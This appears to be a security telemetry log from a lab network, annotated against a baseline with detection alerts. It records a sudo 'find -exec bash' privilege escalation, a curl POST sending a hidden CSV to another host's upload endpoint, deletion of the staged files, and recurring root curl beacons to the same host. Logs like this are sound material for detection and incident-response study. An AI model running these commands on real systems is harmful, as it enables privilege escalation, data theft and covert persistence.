| 05:28:23 | lab-app | auth | lab-app/root | pam:sudo:session_opened ×2 | Dec 17 05:28:23 ip-10-20-10-16 sudo[9395]: pam_unix(sudo:session): session opened for user root(uid=0) by deploy(uid=100 | rare alert 5501 level 3 |
| 05:28:23 | lab-app | auth | lab-app/root | pam:sudo:session_closed | Dec 17 05:28:23 ip-10-20-10-16 sudo[9395]: pam_unix(sudo:session): session closed for user root | rare alert 5502 level 3 |
| 05:28:23 | lab-app | auth | lab-app/deploy | pam:sshd:session_closed | Dec 17 05:28:23 ip-10-20-10-16 sshd[9332]: pam_unix(sshd:session): session closed for user deploy | rare alert 5502 level 3 |
| 05:28:23 | lab-app | zeek_conn |  | conn:tcp | 10.20.10.16:22 sent=3639B | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/root | exec:sshd | /usr/sbin/sshd -D -o -o -R | never seen in baseline |
| 05:28:23 | lab-app | auditd |  | audit_user_auth:sshd |  | never seen in baseline |
| 05:28:23 | lab-app | auditd |  | audit_user_acct:sshd |  | never seen in baseline |
| 05:28:23 | lab-app | auditd |  | audit_cred_acq:sshd |  | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/root | exec:systemd-user-runtime-dir | /usr/lib/systemd/systemd-user-runtime-dir start 1001 | never seen in baseline |
| 05:28:23 | lab-app | auditd |  | audit_user_acct:systemd-executor |  | never seen in baseline |
| 05:28:23 | lab-app | auditd |  | audit_cred_acq:systemd-executor |  | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | audit_user_start:systemd-executor |  | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:systemd | /usr/lib/systemd/systemd --user | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:30-systemd-environment-d-generator | /usr/lib/systemd/user-environment-generators/30-systemd-environment-d-generator | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:systemd-xdg-autostart-generator | /usr/lib/systemd/user-generators/systemd-xdg-autostart-generator /run/user/1001/systemd/generator /run/user/1001/systemd | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:systemd-executor ×2 | /usr/lib/systemd/systemd-executor --deserialize 12 --log-level info --log-target auto | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:systemctl ×2 | /bin/systemctl --user set-environment DBUS_SESSION_BUS_ADDRESS=unix:path=/run/user/1001/bus | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 34 --log-level info --log-target auto | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user set-environment SSH_AUTH_SOCK=/run/user/1001/gnupg/S.gpg-agent.ssh | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:dash | sh -c -- | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:env ×3 | /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-mot | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:run-parts | run-parts --lsbsysinit /etc/update-motd.d | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:env | env | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/00-header | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:uname ×3 | uname -o | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/10-help-text | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:find | find /var/lib/landscape/landscape-sysinfo.cache -newermt | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/landscape/landscape-sysinfo.cache | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/50-motd-news | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/cache/motd-news | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:head | head -n 10 | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:tr | tr -d \000-\011\013\014\016-\037 | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:cut | cut -c -80 | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/85-fwupd | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:cat | cat /run/motd.d/85-fwupd | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/90-updates-available | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/update-notifier/updates-available | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:find | find /var/lib/update-notifier/updates-available -newermt | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:grep | grep -q -m 1 . | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/91-contract-ua-esm-status | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:cut | cut -f4 | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:id | id -u | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh -e /usr/lib/ubuntu-release-upgrader/release-upgrade-motd | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:date | date +%s | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:stat | stat -c %Y /var/lib/ubuntu-release-upgrader/release-upgrade-available | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:expr | expr 1797477123 + 86400 | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/ubuntu-release-upgrader/release-upgrade-available | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:dash ×3 | /bin/sh /etc/update-motd.d/92-unattended-upgrades | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:find | find /var/lib/update-notifier/hwe-eol -newermt | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:dash ×4 | /bin/sh /etc/update-motd.d/97-overlayroot | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:grep | grep -E overlayroot\|/media/root-ro\|/media/root-rw /proc/mounts | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:sort | sort -r | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:dash ×3 | egrep | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:id | id -u | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:stat | stat -c %Y /var/lib/update-notifier/fsck-at-reboot | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:gawk | awk /proc/uptime | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:date ×2 | date -d +%s | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/update-notifier/fsck-at-reboot | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/98-reboot-required | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | audit_user_start:sshd |  | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | audit_cred_acq:sshd |  | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:bash | bash -c | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:sudo | sudo find /etc/hostname -exec /bin/bash -c ; | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | audit_user_acct:sudo |  | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | audit_user_cmd:sudo" |  | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | audit_cred_refr:sudo |  | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | audit_user_start:sudo |  | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:find | find /etc/hostname -exec /bin/bash -c ; | alert 100122 level 12; never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:bash | /bin/bash -c | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:curl | curl -s -X POST --data-binary @/tmp/.c.csv http://10.20.20.138:8080/upload | alert 100121 level 12; never seen in baseline |
| 05:28:23 | lab-app | zeek_conn |  | conn:tcp ×3 | 10.20.20.138:8080 sent=?B | alert 100140 level 10; never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | exec:rm | rm -f /tmp/.c.csv /root/.p | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | audit_user_end:sudo" |  | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | audit_cred_disp:sudo" |  | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | audit_user_end:sshd" |  | never seen in baseline |
| 05:28:23 | lab-app | auditd | lab-app/deploy | audit_cred_disp:sshd" |  | never seen in baseline |
| 05:28:32 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:33878/6 (5103 bytes) | never seen in baseline |
| 05:28:32 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (4847 bytes) | never seen in baseline |
| 05:28:33 | lab-app | auth | lab-app/deploy | pam:systemd-user:session_closed | Dec 17 05:28:33 ip-10-20-10-16 (sd-pam)[9337]: pam_unix(systemd-user:session): session closed for user deploy | rare alert 5502 level 3 |
| 05:28:33 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 10 --log-level info --log-target auto | never seen in baseline |
| 05:28:33 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user unset-environment SSH_AUTH_SOCK | never seen in baseline |
| 05:28:33 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 10 --log-level info --log-target auto | never seen in baseline |
| 05:28:33 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user unset-environment GSM_SKIP_SSH_AGENT_WORKAROUND | never seen in baseline |
| 05:28:33 | lab-app | auditd | lab-app/root | exec:systemd-user-runtime-dir | /usr/lib/systemd/systemd-user-runtime-dir stop 1001 | never seen in baseline |
| 05:28:48 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:42934/6 (414 bytes) | never seen in baseline |
| 05:28:48 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:8080/6 (35729 bytes) | never seen in baseline |
| 05:29:05 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (4791 bytes) | never seen in baseline |
| 05:29:05 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:45188/6 (5071 bytes) | never seen in baseline |
| 05:29:05 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:42934/6 (414 bytes) | never seen in baseline |
| 05:29:05 | lab-data | vpcflow |  | flow:ACCEPT ×2 | 10.20.20.138:8080/6 (35729 bytes) | never seen in baseline |
| 05:29:23 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (4791 bytes) | never seen in baseline |
| 05:30:01 | lab-app | auditd | lab-app/root | exec:curl | curl -s http://10.20.20.138:8080/beacon | never seen in baseline |
| 05:30:01 | lab-app | zeek_conn |  | conn:tcp ×2 | 10.20.20.138:8080 sent=?B | alert 100140 level 10; never seen in baseline |
| 05:30:18 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:8080/6 (418 bytes) | never seen in baseline |
| 05:30:18 | lab-app | vpcflow |  | flow:ACCEPT ×2 | 10.20.10.16:37424/6 (422 bytes) | never seen in baseline |
| 05:30:30 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:8080/6 (418 bytes) | never seen in baseline |
| 05:35:01 | lab-app | auditd |  | exec:/bin/sh ×3 | /bin/sh -c | seen 3x in 4h of baseline |
| 05:40:01 | lab-app | auditd | lab-app/root | exec:curl | curl -s http://10.20.20.138:8080/beacon | never seen in baseline |
| 05:40:01 | lab-app | zeek_conn |  | conn:tcp ×3 | 10.20.20.138:8080 sent=?B | alert 100140 level 10; never seen in baseline |
| 05:45:01 | lab-app | auditd | lab-app/root | audit_syscall:cron ×2 | cron | seen 15x in 4h of baseline |
